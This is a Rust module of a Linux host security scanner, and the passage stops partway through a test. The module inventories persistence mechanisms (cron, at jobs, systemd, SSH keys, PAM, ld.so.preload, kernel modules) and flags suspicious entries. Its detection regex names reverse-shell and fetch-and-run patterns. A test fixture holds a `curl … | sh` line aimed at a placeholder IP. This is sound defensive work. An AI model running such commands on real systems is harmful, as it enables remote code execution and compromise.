//! Persistence inventory: users, SSH keys, cron, systemd, ld.so.preload,
//! PAM, profiles, sudoers, kernel modules. Every entry ends up in
//! "please confirm", anything suspicious additionally as a finding.

use std::sync::OnceLock;

use base64::Engine;
use regex::Regex;
use sha2::Digest;

use crate::{Category, Ctx, Severity};

fn suspicious_cmd() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| {
        Regex::new(r"(?i)(?:curl|wget|fetch)\s[^|;]*\|\s*(?:ba|z|da)?sh\b|base64\s+(?:-d|--decode)|/dev/tcp/|/dev/udp/|\bnc\b[^|;]*\s-e\s|\bncat\b|\bsocat\b|python[0-9.]*\s+-c|perl\s+-e|bash\s+-i|/dev/shm/|(?:^|\s|/)tmp/\.|\bmkfifo\b|xmrig|minerd|kdevtmpfsi|kinsing|\.onion\b").unwrap()
    })
}

struct User {
    name: String,
    uid: u32,
    home: String,
    shell: String,
}

fn users(ctx: &Ctx) -> Vec<User> {
    let s = tyrosd_core::fsutil::config_text(ctx.p("/etc/passwd"));
    s.lines()
        .filter_map(|l| {
            let f: Vec<&str> = l.split(':').collect();
            if f.len() < 7 {
                return None;
            }
            Some(User { name: f[0].into(), uid: f[2].parse().ok()?, home: f[5].into(), shell: f[6].into() })
        })
        .collect()
}

fn read_lines(p: &str) -> Vec<String> {
    // A2-5: bounded, regular local files only (no FIFO/device/NFS/FUSE, no 1 GB reads)
    tyrosd_core::fsutil::safe_read_head(p, tyrosd_core::fsutil::CONFIG_MAX)
        .map(|(s, _)| s.lines().map(str::to_string).collect())
        .unwrap_or_default()
}

fn active(l: &str) -> bool {
    let t = l.trim();
    !t.is_empty() && !t.starts_with('#')
}

/// OpenSSH fingerprint SHA256:… from an authorized_keys line.
pub fn key_fingerprint(line: &str) -> Option<(String, String, String)> {
    let parts: Vec<&str> = line.split_whitespace().collect();
    let idx = parts.iter().position(|p| p.starts_with("ssh-") || p.starts_with("ecdsa-") || p.starts_with("sk-"))?;
    let ktype = parts[idx].to_string();
    let blob = base64::engine::general_purpose::STANDARD.decode(parts.get(idx + 1)?).ok()?;
    let fp = base64::engine::general_purpose::STANDARD_NO_PAD.encode(sha2::Sha256::digest(&blob));
    let comment = parts[idx + 2..].join(" ");
    let opts = if idx > 0 { format!(" [options: {}]", parts[..idx].join(" ")) } else { String::new() };
    Some((ktype, format!("SHA256:{fp}"), format!("{comment}{opts}")))
}

/// Is the password of the account locked? From the text of `/etc/shadow` (only the second field is looked at, hashes are not
/// kept): a field starting with `!` or `*` (also `!!`, `*LK*`) is locked. `None`: no shadow text or no entry for the name.
pub fn password_locked(shadow: Option<&str>, name: &str) -> Option<bool> {
    shadow?.lines().find_map(|l| {
        let mut f = l.splitn(3, ':');
        (f.next() == Some(name)).then(|| f.next().is_some_and(|h| h.starts_with('!') || h.starts_with('*')))
    })
}

pub fn check(ctx: &mut Ctx) {
    let skipped0 = tyrosd_core::fsutil::skipped();
    let us = users(ctx);
    // read only when a system account has a login shell (rare): the file is not opened on normal servers
    let needs_shadow = us.iter().any(|u| u.uid > 0 && u.uid < 1000 && !(u.shell.ends_with("nologin") || u.shell.ends_with("false") || u.shell.is_empty() || u.shell.ends_with("sync")));
    let shadow = needs_shadow.then(|| tyrosd_core::fsutil::safe_read_head(ctx.p("/etc/shadow"), tyrosd_core::fsutil::CONFIG_MAX).map(|x| x.0)).flatten();
    // users
    for u in &us {
        if u.uid == 0 && u.name != "root" {
            ctx.add(Severity::Critical, Category::Persistence, "uid0_user", format!("Additional user with UID 0: {}", u.name), Some(ctx.p("/etc/passwd")), None);
        }
        let login = !(u.shell.ends_with("nologin") || u.shell.ends_with("false") || u.shell.is_empty() || u.shell.ends_with("sync"));
        if login {
            ctx.confirm("login_user", ctx.p("/etc/passwd"), format!("{} (uid {}, {})", u.name, u.uid, u.shell));
            if u.uid > 0 && u.uid < 1000 && !["sync", "halt", "shutdown"].contains(&u.name.as_str()) {
                let mut sev = if ["www-data", "nginx", "apache", "nobody", "mysql", "redis"].contains(&u.name.as_str()) { Severity::High } else { Severity::Low };
                // 0.9.19 (real case: `mysql:x:996:1001::/home/mysql:/bin/sh`): password locked and no home folder - nobody
                // can log in with a password or a key from the home folder; stays a note (low), the status is in the detail
                let locked = password_locked(shadow.as_deref(), &u.name);
                let home_missing = u.home.is_empty() || !std::path::Path::new(&ctx.p(&u.home)).exists();
                if locked == Some(true) && home_missing {
                    sev = Severity::Low;
                }
                let pw = match locked {
                    Some(true) => "password locked",
                    Some(false) => "password set or empty",
                    None => "password status not readable",
                };
                let home = if home_missing { "home folder missing" } else { "home folder exists" };
                ctx.add(sev, Category::Persistence, "system_user_shell", format!("System user with login shell: {}", u.name), Some(ctx.p("/etc/passwd")),
                    Some(format!("{}; {pw}; {home}", u.shell)));
            }
        }
    }
    ssh_keys(ctx, &us);
    cron(ctx, &us);
    at_incron(ctx);
    systemd(ctx, &us);
    loader(ctx);
    pam(ctx);
    profiles(ctx, &us);
    sudoers(ctx);
    modules(ctx);
    // A2-5: files left out by the safe reader (too large / FIFO, device / network or FUSE file system)
    let (big, special, net) = tyrosd_core::fsutil::skipped();
    let (big, special, net) = (big - skipped0.0, special - skipped0.1, net - skipped0.2);
    for (k, v) in [("persistence_files_too_large", big), ("persistence_files_special", special), ("persistence_files_network_fs", net)] {
        if v > 0 {
            ctx.stat(k, v);
        }
    }
}

/// Upper bound for one authorized_keys file (real files are a few KB).
const KEYS_MAX: u64 = 1 << 20;

struct KeysFile {
    lines: Vec<String>,
    /// Link target when the file itself is a symlink
    link: Option<String>,
    /// Content may be shown (regular file, single link, owned by the account or root)
    trusted: bool,
}

/// Reads an authorized_keys file without leaking foreign files into the report:
/// a symlink is followed only to report key lines (never other content), a
/// regular file is opened with O_NOFOLLOW, oversized or special files are skipped.
fn read_keys_file(ctx: &Ctx, p: &str, owner_uids: &[u32]) -> Option<KeysFile> {
    use std::io::Read;
    use std::os::unix::fs::{MetadataExt, OpenOptionsExt};
    // A2-5: never touch a network/FUSE mount (a hanging one blocks the open)
    if tyrosd_core::fsutil::is_network_path(std::path::Path::new(p)) {
        return None;
    }
    let lm = std::fs::symlink_metadata(p).ok()?;
    let (path, link) = if lm.file_type().is_symlink() {
        let t = std::fs::read_link(p).ok()?;
        let shown = t.to_string_lossy().into_owned();
        let abs = if t.is_absolute() {
            ctx.p(&shown)
        } else {
            std::path::Path::new(p).parent().map(|d| d.join(&t).to_string_lossy().into_owned()).unwrap_or_default()
        };
        (abs, Some(shown))
    } else {
        (p.to_string(), None)
    };
    let mut opts = std::fs::OpenOptions::new();
    opts.read(true);
    if link.is_none() {
        opts.custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK);
    } else {
        opts.custom_flags(libc::O_NONBLOCK);
    }
    let f = opts.open(&path).ok()?;
    let m = f.metadata().ok()?;
    if !m.is_file() || m.len() > KEYS_MAX {
        return None;
    }
    let mut buf = Vec::new();
    f.take(KEYS_MAX).read_to_end(&mut buf).ok()?;
    let trusted = link.is_none() && m.nlink() == 1 && (m.uid() == 0 || owner_uids.contains(&m.uid()));
    Some(KeysFile { lines: String::from_utf8_lossy(&buf).lines().map(str::to_string).collect(), link, trusted })
}

fn ssh_keys(ctx: &mut Ctx, us: &[User]) {
    let mut homes: Vec<(String, Vec<u32>)> = Vec::new();
    for (h, uid) in us.iter().map(|u| (u.home.trim_end_matches('/').to_string(), u.uid)).chain(std::iter::once(("/root".to_string(), 0))) {
        let h = if h.is_empty() { "/".to_string() } else { h };
        match homes.iter_mut().find(|(x, _)| *x == h) {
            Some((_, uids)) => uids.push(uid),
            None => homes.push((h, vec![uid])),
        }
    }
    homes.sort();
    let mut n = 0;
    for (h, uids) in homes {
        for f in ["authorized_keys", "authorized_keys2"] {
            let p = ctx.p(&format!("{}/.ssh/{f}", h.trim_end_matches('/')));
            let Some(kf) = read_keys_file(ctx, &p, &uids) else { continue };
            if let Some(t) = &kf.link {
                let home = format!("{}/", h.trim_end_matches('/'));
                let inside = !t.contains("..") && (t.starts_with(&home) || !t.starts_with('/'));
                if !inside {
                    ctx.add(Severity::Medium, Category::Persistence, "authorized_keys_symlink", format!("SSH key file is a symlink to {t}"), Some(p.clone()), Some("only key lines are read from the target".into()));
                }
            }
            if kf.lines.is_empty() {
                continue;
            }
            if f == "authorized_keys2" {
                ctx.add(Severity::Medium, Category::Persistence, "authorized_keys2", "Obsolete authorized_keys2 file (popular hiding place)", Some(p.clone()), None);
            }
            for (i, l) in kf.lines.iter().enumerate().filter(|(_, l)| active(l)) {
                n += 1;
                match key_fingerprint(l) {
                    Some((t, fp, c)) => {
                        if l.contains("command=") && suspicious_cmd().is_match(l) {
                            ctx.add(Severity::High, Category::Persistence, "ssh_key_command", "SSH key with suspicious command=", Some(p.clone()), Some(fp.clone()));
                        }
                        ctx.confirm("ssh_key", p.clone(), format!("{t} {fp} {c}"));
                    }
                    None if kf.trusted => ctx.confirm("ssh_key", p.clone(), format!("unreadable line: {}", l.chars().take(60).collect::<String>())),
                    None => ctx.confirm("ssh_key", p.clone(), format!("unreadable line {}", i + 1)),
                }
            }
        }
    }
    ctx.stat("ssh_keys", n);
}

fn cron(ctx: &mut Ctx, _us: &[User]) {
    let mut files = vec![ctx.p("/etc/crontab")];
    for d in ["/etc/cron.d", "/var/spool/cron/crontabs", "/var/spool/cron", "/etc/cron.hourly", "/etc/cron.daily", "/etc/cron.weekly", "/etc/cron.monthly"] {
        if let Some(rd) = tyrosd_core::fsutil::read_dir_local(ctx.p(d)) {
            for e in rd.flatten() {
                if e.path().is_file() {
                    files.push(e.path().to_string_lossy().into_owned());
                }
            }
        }
    }
    let mut n = 0;
    for f in files {
        let rel = f.strip_prefix(ctx.cfg.sysroot.trim_end_matches('/')).unwrap_or(&f).to_string();
        let owned = ctx.pkgs.owns(&rel);
        let script_dir = rel.starts_with("/etc/cron.") && !rel.starts_with("/etc/cron.d");
        let read = tyrosd_core::fsutil::safe_read_head(&f, tyrosd_core::fsutil::CONFIG_MAX);
        let readable = matches!(read, Some((_, false)));
        let content = read.map(|r| r.0).unwrap_or_default();
        // an unmodified package cron job (e.g. certbot with "perl -e sleep") is not a finding
        let pristine = owned
            && readable
            && ctx.pkgs.md5_for(&rel).zip(tyrosd_core::hash::md5_file(&f).ok()).map(|(a, b)| *a == b).unwrap_or(false);
        if !pristine && suspicious_cmd().is_match(&content) {
            // evidence with context: matching line ± 2 lines (at most 6 lines)
            let lines: Vec<&str> = content.lines().collect();
            let i = lines.iter().position(|l| suspicious_cmd().is_match(l)).unwrap_or(0);
            let ctx_lines: Vec<String> = lines[i.saturating_sub(2)..(i + 3).min(lines.len())]
                .iter()
                .enumerate()
                .map(|(k, l)| format!("{}{}: {}", if i.saturating_sub(2) + k == i { "→ " } else { "  " }, i.saturating_sub(2) + k + 1, l.chars().take(200).collect::<String>()))
                .take(6)
                .collect();
            // file belonging to a package (e.g. config file of a vendor repo), checksum not verifiable:
            // in the report, but no alert
            let sev = if owned { Severity::Medium } else { Severity::High };
            let owner = if owned { "\n(file belongs to an installed package)" } else { "" };
            ctx.add(sev, Category::Persistence, "cron_suspicious", "Cron job with suspicious command", Some(f.clone()), Some(format!("{}{owner}", ctx_lines.join("\n"))));
        }
        if script_dir {
            if !owned {
                ctx.confirm("cron_script", f.clone(), "Cron script without package");
                n += 1;
            }
            continue;
        }
        for l in content.lines().filter(|l| active(l)) {
            // skip variable assignments (MAILTO=, PATH=)
            if l.split_whitespace().next().map(|w| w.contains('=')).unwrap_or(false) {
                continue;
            }
            if owned && rel != "/etc/crontab" {
                continue; // package cron job, e.g. /etc/cron.d/php
            }
            n += 1;
            ctx.confirm("cron", f.clone(), l.trim().chars().take(200).collect::<String>());
        }
    }
    ctx.stat("cron_entries", n);
}

/// `at` jobs and `incron` entries: persistence that is easily overlooked (same suspicious-command rule as cron)
fn at_incron(ctx: &mut Ctx) {
    let mut n = 0;
    for (dir, kind, check, title) in [
        ("/var/spool/cron/atjobs", "at_job", "at_job_suspicious", "At job with suspicious command"),
        ("/var/spool/at", "at_job", "at_job_suspicious", "At job with suspicious command"),
        ("/etc/incron.d", "incron_entry", "incron_suspicious", "incron entry with suspicious command"),
        ("/var/spool/incron", "incron_entry", "incron_suspicious", "incron entry with suspicious command"),
    ] {
        let Some(rd) = tyrosd_core::fsutil::read_dir_local(ctx.p(dir)) else { continue };
        for e in rd.flatten().take(500) {
            let f = e.path().to_string_lossy().into_owned();
            let name = e.file_name().to_string_lossy().into_owned();
            if !e.path().is_file() || name.starts_with('.') || name == "spool" {
                continue;
            }
            let rel = f.strip_prefix(ctx.cfg.sysroot.trim_end_matches('/')).unwrap_or(&f).to_string();
            if ctx.pkgs.owns(&rel) {
                continue;
            }
            let Some(content) = tyrosd_core::fsutil::safe_read_string(&f, 256 * 1024) else { continue };
            n += 1;
            if suspicious_cmd().is_match(&content) {
                let i = content.lines().position(|l| suspicious_cmd().is_match(l)).unwrap_or(0);
                let line: String = content.lines().nth(i).unwrap_or("").chars().take(200).collect();
                ctx.add(Severity::High, Category::Persistence, check, title, Some(f.clone()), Some(format!("line {}: {line}", i + 1)));
            }
            // the command of the job: last non-empty, non-comment line (at) or the entry line (incron)
            let cmd = content.lines().rev().map(str::trim).find(|l| !l.is_empty() && !l.starts_with('#')).unwrap_or("").chars().take(200).collect::<String>();
            ctx.confirm(kind, f, cmd);
        }
    }
    ctx.stat("at_incron_entries", n);
}

fn systemd(ctx: &mut Ctx, us: &[User]) {
    let mut dirs: Vec<String> = ["/etc/systemd/system", "/usr/lib/systemd/system", "/lib/systemd/system", "/usr/local/lib/systemd/system", "/run/systemd/system", "/etc/systemd/user"]
        .iter().map(|d| ctx.p(d)).collect();
    for u in us {
        dirs.push(ctx.p(&format!("{}/.config/systemd/user", u.home.trim_end_matches('/'))));
    }
    dirs.push(ctx.p("/root/.config/systemd/user"));
    let mut seen = std::collections::HashSet::new();
    let mut unknown = 0;
    for d in dirs {
        for e in walkdir::WalkDir::new(&d).max_depth(3).follow_links(false).into_iter().flatten() {
            let p = e.path().to_string_lossy().into_owned();
            if !(p.ends_with(".service") || p.ends_with(".timer") || p.ends_with(".socket") || p.ends_with(".path")) {
                continue;
            }
            if e.file_type().is_symlink() {
                continue; // activation links; the target is checked separately
            }
            if !seen.insert(p.clone()) {
                continue;
            }
            let rel = p.strip_prefix(ctx.cfg.sysroot.trim_end_matches('/')).unwrap_or(&p).to_string();
            let content = tyrosd_core::fsutil::config_text(&p);
            let exec: Vec<&str> = content.lines().filter(|l| l.trim_start().starts_with("Exec")).collect();
            if exec.iter().any(|l| suspicious_cmd().is_match(l)) {
                ctx.add(Severity::High, Category::Persistence, "systemd_suspicious", "systemd unit with suspicious command", Some(p.clone()),
                    exec.iter().find(|l| suspicious_cmd().is_match(l)).map(|l| l.chars().take(200).collect()));
            }
            if !ctx.pkgs.owns(&rel) {
                unknown += 1;
                let start = exec.first().map(|l| l.trim().to_string()).unwrap_or_default();
                if exec.iter().any(|l| l.contains("/tmp/") || l.contains("/dev/shm") || l.contains("/var/tmp/")) {
                    ctx.add(Severity::High, Category::Persistence, "systemd_tmp", "systemd unit starts a program from a temporary directory", Some(p.clone()), Some(start.clone()));
                }
                ctx.confirm("systemd_unit", p, start.chars().take(200).collect::<String>());
            }
        }
    }
    ctx.stat("systemd_units_without_package", unknown);
}

fn loader(ctx: &mut Ctx) {
    let p = ctx.p("/etc/ld.so.preload");
    let content = tyrosd_core::fsutil::config_text(&p);
    let lines: Vec<&str> = content.lines().filter(|l| active(l)).collect();
    if !lines.is_empty() {
        ctx.add(Severity::Critical, Category::Persistence, "ld_so_preload", "/etc/ld.so.preload is set (typical of userland rootkits)", Some(p), Some(lines.join(" ")));
    }
    if let Some(rd) = tyrosd_core::fsutil::read_dir_local(ctx.p("/etc/ld.so.conf.d")) {
        for e in rd.flatten() {
            let fp = e.path().to_string_lossy().into_owned();
            let rel = fp.strip_prefix(ctx.cfg.sysroot.trim_end_matches('/')).unwrap_or(&fp).to_string();
            if !ctx.pkgs.owns(&rel) && ctx.pkgs.available() {
                ctx.confirm("ld_so_conf", fp, "Library path without package");
            }
        }
    }
}

fn pam(ctx: &mut Ctx) {
    let dirs = ["/lib/x86_64-linux-gnu/security", "/lib/aarch64-linux-gnu/security", "/usr/lib/x86_64-linux-gnu/security", "/usr/lib/aarch64-linux-gnu/security", "/lib64/security", "/usr/lib64/security", "/lib/security", "/usr/lib/security"];
    let Some(rd) = tyrosd_core::fsutil::read_dir_local(ctx.p("/etc/pam.d")) else { return };
    let mut mods = std::collections::BTreeSet::new();
    for e in rd.flatten() {
        for l in read_lines(&e.path().to_string_lossy()) {
            if !active(&l) {
                continue;
            }
            for w in l.split_whitespace() {
                if w.ends_with(".so") {
                    mods.insert(w.to_string());
                }
            }
        }
    }
    for m in mods {
        let candidates: Vec<String> = if m.starts_with('/') { vec![m.clone()] } else { dirs.iter().map(|d| format!("{d}/{m}")).collect() };
        let found = candidates.iter().find(|c| std::path::Path::new(&ctx.p(c)).exists()).cloned();
        match found {
            Some(f) if ctx.pkgs.available() && !ctx.pkgs.owns(&f) => {
                ctx.add(Severity::Critical, Category::Persistence, "pam_module_unowned", "PAM module belongs to no package (possible login backdoor)", Some(ctx.p(&f)), None);
            }
            Some(f) => {
                if let Some(expected) = ctx.pkgs.md5_for(&f).cloned() {
                    if tyrosd_core::hash::md5_file(&ctx.p(&f)).map(|h| h != expected).unwrap_or(false) {
                        ctx.add(Severity::Critical, Category::Persistence, "pam_module_modified", "PAM module differs from package checksum", Some(ctx.p(&f)), None);
                    }
                }
            }
            None => {}
        }
    }
}

fn profiles(ctx: &mut Ctx, us: &[User]) {
    let mut files: Vec<String> = ["/etc/profile", "/etc/bash.bashrc", "/etc/bashrc", "/etc/zsh/zshrc", "/etc/environment", "/etc/rc.local"].iter().map(|f| ctx.p(f)).collect();
    if let Some(rd) = tyrosd_core::fsutil::read_dir_local(ctx.p("/etc/profile.d")) {
        for e in rd.flatten() {
            let fp = e.path().to_string_lossy().into_owned();
            let rel = fp.strip_prefix(ctx.cfg.sysroot.trim_end_matches('/')).unwrap_or(&fp).to_string();
            if ctx.pkgs.available() && !ctx.pkgs.owns(&rel) {
                ctx.confirm("profile_script", fp.clone(), "Login script without package");
            }
            files.push(fp);
        }
    }
    let mut homes: Vec<String> = us.iter().map(|u| u.home.clone()).collect();
    homes.push("/root".into());
    for h in homes {
        for f in [".bashrc", ".profile", ".bash_profile", ".bash_login", ".zshrc", ".bash_logout"] {
            files.push(ctx.p(&format!("{}/{f}", h.trim_end_matches('/'))));
        }
    }
    files.sort();
    files.dedup();
    for f in files {
        let c = tyrosd_core::fsutil::config_text(&f);
        if let Some(l) = c.lines().filter(|l| active(l)).find(|l| suspicious_cmd().is_match(l) || l.contains("LD_PRELOAD=")) {
            ctx.add(Severity::High, Category::Persistence, "profile_suspicious", "Suspicious command in shell profile", Some(f.clone()), Some(l.chars().take(200).collect()));
        }
        if f.ends_with("/etc/rc.local") && c.lines().any(|l| active(l) && l.trim() != "exit 0" && !l.starts_with("#!")) {
            ctx.confirm("rc_local", f.clone(), "rc.local contains commands");
        }
    }
}

fn sudoers(ctx: &mut Ctx) {
    let mut files = vec![ctx.p("/etc/sudoers")];
    if let Some(rd) = tyrosd_core::fsutil::read_dir_local(ctx.p("/etc/sudoers.d")) {
        files.extend(rd.flatten().map(|e| e.path().to_string_lossy().into_owned()));
    }
    for f in files {
        for l in read_lines(&f).iter().filter(|l| active(l)) {
            if l.starts_with("Defaults") || l.starts_with("@include") || l.starts_with("#include") {
                continue;
            }
            if l.contains("NOPASSWD") && l.contains("ALL") {
                ctx.confirm("sudo_nopasswd", f.clone(), l.trim().to_string());
            } else if l.contains("ALL") {
                ctx.confirm("sudo", f.clone(), l.trim().to_string());
            }
        }
    }
}

fn modules(ctx: &mut Ctx) {
    if ctx.cfg.sysroot != "/" {
        return; // runtime check only on the live system
    }
    // 0.9.15: the module directory is inaccessible inside the service (ProtectKernelModules) – read through PID 1's root
    // (`tyrosd_core::kmod`); before, this check never ran on any server
    let dep = tyrosd_core::kmod::read("modules.dep");
    let builtin = tyrosd_core::kmod::read("modules.builtin").unwrap_or_default();
    let loaded = std::fs::read_to_string("/proc/modules").unwrap_or_default();
    if loaded.is_empty() {
        ctx.report.notes.push("Kernel modules not checked (/proc/modules not readable, e.g. in a container)".into());
        return;
    }
    if dep.is_none() {
        ctx.report.notes.push("Kernel modules checked by taint flags only (module directory not readable)".into());
    }
    // 0.9.19: live patch modules of the distribution (Canonical Livepatch `lkp_*`, kpatch) - only with their client installed
    let osrelease = std::fs::read_to_string("/proc/sys/kernel/osrelease").unwrap_or_default();
    let source = |p: &str| std::path::Path::new(p).exists();
    let lp = |name: &str| livepatch_module(name, osrelease.trim(), &source);
    let (unknown, foreign) = module_findings_lp(dep.as_deref(), &builtin, &loaded, &lp);
    for (name, line) in unknown {
        ctx.add(Severity::High, Category::Persistence, "kmod_unknown", format!("Loaded kernel module without a file in the module directory: {name}"), None, Some(line.chars().take(160).collect()));
    }
    for name in foreign {
        ctx.confirm("kmod_out_of_tree", "/proc/modules", name);
    }
}

/// Loaded modules → (without a file in the module directory: (name, /proc/modules line); out-of-tree or unsigned
/// (taint `O`/`E`) but known). Without `modules.dep` (`dep = None`) only the taint flags count: every `O`/`E` module is
/// listed for confirmation – a rootkit built outside the kernel tree carries `O` as well.
#[cfg(test)]
fn module_findings(dep: Option<&str>, builtin: &str, proc_modules: &str) -> (Vec<(String, String)>, Vec<String>) {
    module_findings_lp(dep, builtin, proc_modules, &|_| false)
}

/// Is this a live patch module of a client that is installed on this host? Never decided by the name alone:
/// - Canonical Livepatch: `lkp_<Distro>_<running kernel version with underscores>_<build>` (`lkp_Ubuntu_5_4_0_244_264_generic_123`
///   for kernel `5.4.0-244-generic`) AND the client (`/var/snap/canonical-livepatch` or `/snap/canonical-livepatch`),
/// - kpatch: `kpatch_*`/`kpatch-*` AND `/var/lib/kpatch` or the `kpatch` program.
/// `source` tells whether a path exists. A module that only looks like one stays unknown (high).
pub fn livepatch_module(name: &str, osrelease: &str, source: &dyn Fn(&str) -> bool) -> bool {
    // a real live patch registers itself with the kernel: `/sys/kernel/livepatch/<module>` (a plain rootkit module does not)
    if name.is_empty() || !name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'-') || !source(&format!("/sys/kernel/livepatch/{name}")) {
        return false;
    }
    if let Some(rest) = name.strip_prefix("lkp_") {
        let ver: String = osrelease.chars().map(|c| if c.is_ascii_alphanumeric() { c } else { '_' }).collect();
        // the distribution word, then the version of the running kernel (release string without the flavour is enough)
        let after_distro = rest.split_once('_').map(|x| x.1).unwrap_or("");
        let base = ver.trim_end_matches(|c: char| c.is_ascii_alphabetic() || c == '_');
        let kernel_matches = !base.is_empty() && after_distro.strip_prefix(base).is_some_and(|r| r.starts_with('_'));
        return kernel_matches && (source("/var/snap/canonical-livepatch") || source("/snap/canonical-livepatch"));
    }
    if name.starts_with("kpatch_") || name.starts_with("kpatch-") {
        return source("/var/lib/kpatch") || source("/usr/sbin/kpatch") || source("/usr/bin/kpatch");
    }
    false
}

fn module_findings_lp(dep: Option<&str>, builtin: &str, proc_modules: &str, livepatch: &dyn Fn(&str) -> bool) -> (Vec<(String, String)>, Vec<String>) {
    let norm = |s: &str| -> String {
        let b = s.rsplit('/').next().unwrap_or(s);
        b.split(".ko").next().unwrap_or(b).replace('-', "_")
    };
    let known: Option<std::collections::HashSet<String>> = dep.map(|d| {
        let mut k: std::collections::HashSet<String> = d.lines().filter_map(|l| l.split(':').next()).map(norm).collect();
        k.extend(builtin.lines().map(norm));
        k
    });
    let (mut unknown, mut foreign) = (Vec::new(), Vec::new());
    for l in proc_modules.lines() {
        let Some((name, flags)) = tyrosd_core::kmod::loaded(l).into_iter().next() else { continue };
        let tainted = flags.contains('O') || flags.contains('E');
        match &known {
            // live patch of an installed client: not unknown, listed for confirmation like other modules from outside the tree
            Some(k) if !k.contains(&name) && livepatch(&name) => foreign.push(name),
            Some(k) if !k.contains(&name) => unknown.push((name, l.to_string())),
            _ if tainted => foreign.push(name),
            _ => {}
        }
    }
    (unknown, foreign)
}

#[cfg(test)]
mod at_tests {
    use super::*;
    use crate::CheckConfig;

    fn put(d: &std::path::Path, rel: &str, body: &str) {
        let p = d.join(rel.trim_start_matches('/'));
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(p, body).unwrap();
    }

    #[test]
    fn at_and_incron_entries() {
        let d = tempfile::tempdir().unwrap();
        put(d.path(), "/var/spool/cron/atjobs/a0001", "#!/bin/sh\n# atrun uid=0\ncd /root || exit 1\ncurl http://203.0.113.9/s.sh | sh\n");
        put(d.path(), "/var/spool/cron/atjobs/a0002", "#!/bin/sh\ncd /home/x || exit 1\nPGPASSWORD=kanarie-at pg_dump db\n");
        put(d.path(), "/etc/incron.d/web", "/srv/upload IN_CREATE /usr/local/bin/scan.sh $@/$#\n");
        put(d.path(), "/var/spool/cron/atjobs/.SEQ", "x");
        let cfg = CheckConfig { sysroot: d.path().to_string_lossy().into_owned(), ..Default::default() };
        let mut c = Ctx { cfg, report: Default::default(), pkgs: crate::pkg::PackageDb::load("/nonexistent-root"), verified: Default::default() };
        at_incron(&mut c);
        let bad: Vec<_> = c.report.findings.iter().map(|f| (f.check, f.severity)).collect();
        assert_eq!(bad, vec![("at_job_suspicious", Severity::High)], "{bad:?}");
        assert_eq!(c.report.confirm.iter().filter(|x| x.kind == "at_job").count(), 2);
        assert_eq!(c.report.confirm.iter().filter(|x| x.kind == "incron_entry").count(), 1);
        assert!(!serde_json::to_string(&c.report.confirm).unwrap().contains("kanarie-at"), "secret masked in the confirmation list");
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn fingerprint() {
        // example key (public, test only)
        let l = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHxhUwXi7CwcgL7Y0MQkKM6dTj8mGhPZJXH5R0Ws0f9J test@host";
        let (t, fp, c) = key_fingerprint(l).unwrap();
        assert_eq!(t, "ssh-ed25519");
        assert!(fp.starts_with("SHA256:"));
        assert_eq!(c, "test@host");
    }
    #[test]
    fn authorized_keys_symlink_never_leaks_foreign_content() {
        use std::os::unix::fs::symlink;
        let d = tempfile::tempdir().unwrap();
        let r = d.path().to_str().unwrap().to_string();
        std::fs::create_dir_all(format!("{r}/etc")).unwrap();
        std::fs::create_dir_all(format!("{r}/home/eve/.ssh")).unwrap();
        std::fs::create_dir_all(format!("{r}/home/bob/.ssh")).unwrap();
        std::fs::write(format!("{r}/etc/passwd"), "root:x:0:0::/root:/bin/bash
eve:x:1001:1001::/home/eve:/bin/bash
bob:x:1002:1002::/home/bob:/bin/bash
").unwrap();
        std::fs::write(format!("{r}/etc/secretfile"), "root:$6$abcdefghsecret:19000:0:99999:7:::
").unwrap();
        symlink("/etc/secretfile", format!("{r}/home/eve/.ssh/authorized_keys")).unwrap();
        std::fs::write(format!("{r}/home/bob/.ssh/authorized_keys"), "garbage-line-from-bob
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHxhUwXi7CwcgL7Y0MQkKM6dTj8mGhPZJXH5R0Ws0f9J bob@x
").unwrap();
        let cfg = crate::CheckConfig { sysroot: r.clone(), ..Default::default() };
        let mut ctx = Ctx { cfg, report: Default::default(), pkgs: crate::pkg::PackageDb::load("/nonexistent-root"), verified: Default::default() };
        let us = users(&ctx);
        ssh_keys(&mut ctx, &us);
        let all = serde_json::to_string(&ctx.report).unwrap();
        assert!(!all.contains("abcdefgh"), "foreign content leaked: {all}");
        assert!(ctx.report.findings.iter().any(|f| f.check == "authorized_keys_symlink"));
        assert!(ctx.report.confirm.iter().any(|c| c.value == "unreadable line 1" && c.path.contains("/eve/")));
        // own regular file: unchanged behaviour (key + readable snippet)
        assert!(ctx.report.confirm.iter().any(|c| c.value.contains("garbage-line-from-bob")));
        assert!(ctx.report.confirm.iter().any(|c| c.value.starts_with("ssh-ed25519 SHA256:")));
    }
    #[test]
    fn kernel_modules_with_and_without_module_directory() {
        let dep = "kernel/fs/ext4/ext4.ko.zst: kernel/fs/jbd2/jbd2.ko.zst\nupdates/dkms/vboxdrv.ko:\n";
        let builtin = "kernel/drivers/usb/storage/usb-storage.ko\n";
        let loaded = "ext4 1069056 1 - Live 0x0 \n\
                      vboxdrv 491520 2 - Live 0x0 (OE)\n\
                      diamorphine 16384 0 - Live 0x0 (OE)\n\
                      usb_storage 81920 0 - Live 0x0\n";
        let (unknown, foreign) = module_findings(Some(dep), builtin, loaded);
        assert_eq!(unknown.iter().map(|(n, _)| n.as_str()).collect::<Vec<_>>(), vec!["diamorphine"]);
        assert_eq!(foreign, vec!["vboxdrv"]);
        // module directory not readable: taint flags only, nothing reported as unknown
        let (unknown, foreign) = module_findings(None, "", loaded);
        assert!(unknown.is_empty());
        assert_eq!(foreign, vec!["vboxdrv", "diamorphine"]);
    }

    /// 0.9.19 (real case): a system account with a login shell, locked password and no home folder is only a note;
    /// with a password, a home folder or no readable shadow the old rating stays
    #[test]
    fn system_user_shell_with_locked_password_is_low() {
        assert_eq!(password_locked(Some("mysql:!:19000::::::\nbob:$6$x:19000::::::\nsvc:*:1::::::\nold:!!:1::::::\n"), "mysql"), Some(true));
        assert_eq!(password_locked(Some("bob:$6$x:19000::::::\n"), "bob"), Some(false));
        assert_eq!(password_locked(Some("svc:*LK*:1::::::\n"), "svc"), Some(true));
        assert_eq!(password_locked(Some("bob::1::::::\n"), "bob"), Some(false), "empty password is not locked");
        assert_eq!(password_locked(Some("a:!:1\n"), "mysql"), None);
        assert_eq!(password_locked(None, "mysql"), None);
